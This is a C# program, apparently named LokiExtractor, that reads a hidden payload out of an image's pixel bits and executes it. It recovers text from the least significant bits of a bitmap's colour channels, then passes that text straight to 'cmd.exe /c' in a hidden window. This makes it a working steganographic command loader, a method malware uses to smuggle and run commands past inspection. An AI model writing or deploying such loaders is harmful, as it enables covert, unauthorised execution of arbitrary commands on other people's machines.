namespace LokiExtractor
{
    using System;
    using System.Collections;
    using System.Diagnostics;
    using System.Drawing;
    internal class Program
    {
        static void Main(string[] args)
        {
            string data = "";
            Bitmap bitmap = new Bitmap(args[0]);
            int totalBits = int.Parse(args[1]);
            byte[]? arr = Extract(bitmap, totalBits);
            if (arr != null)
            {
                data = System.Text.Encoding.UTF8.GetString(arr);
                Console.WriteLine(data);
            }

            ProcessStartInfo startInfo = new ProcessStartInfo
            {
                FileName = "cmd.exe",
                Arguments = $"/c {data}",
                CreateNoWindow = true,
                UseShellExecute = false 
            };

            Process.Start(startInfo);

        }

        public static byte[]? Extract(Bitmap bitmap, int totalBits)
        {
            // 1. Initialize the byte array. We add 7 before dividing by 8 
            // to ensure we round up for any partial bytes.
            int byteCount = (totalBits + 7) / 8;
            byte[] extractedBytes = new byte[byteCount];
            int bitIndex = 0;

            for (int y = 0; y < bitmap.Height; y++)
            {
                for (int x = 0; x < bitmap.Width; x++)
                {
                    // Get the current pixel's color
                    Color pixel = bitmap.GetPixel(x, y);

                    // Put channels in an array to loop through them (R, G, then B)
                    int[] channels = { pixel.R, pixel.G, pixel.B };

                    foreach (int colorValue in channels)
                    {
                        if (bitIndex < totalBits)
                        {
                            int byteIdx = bitIndex / 8;

                            // Extract the Least Significant Bit (0 or 1)
                            int lsb = colorValue & 1;

                            // IMPORTANT: We shift the bit into the position based on MSB-first.
                            // This matches your encoder's: (currentByte >> (7 - (bitIndex % 8)))
                            extractedBytes[byteIdx] |= (byte)(lsb << (7 - (bitIndex % 8)));

                            bitIndex++;
                        }
                        else
                        {
                            // If we've reached totalBits, return the result immediately
                            return extractedBytes;
                        }
                    }
                }
            }

            return extractedBytes;
        }
    }
    }

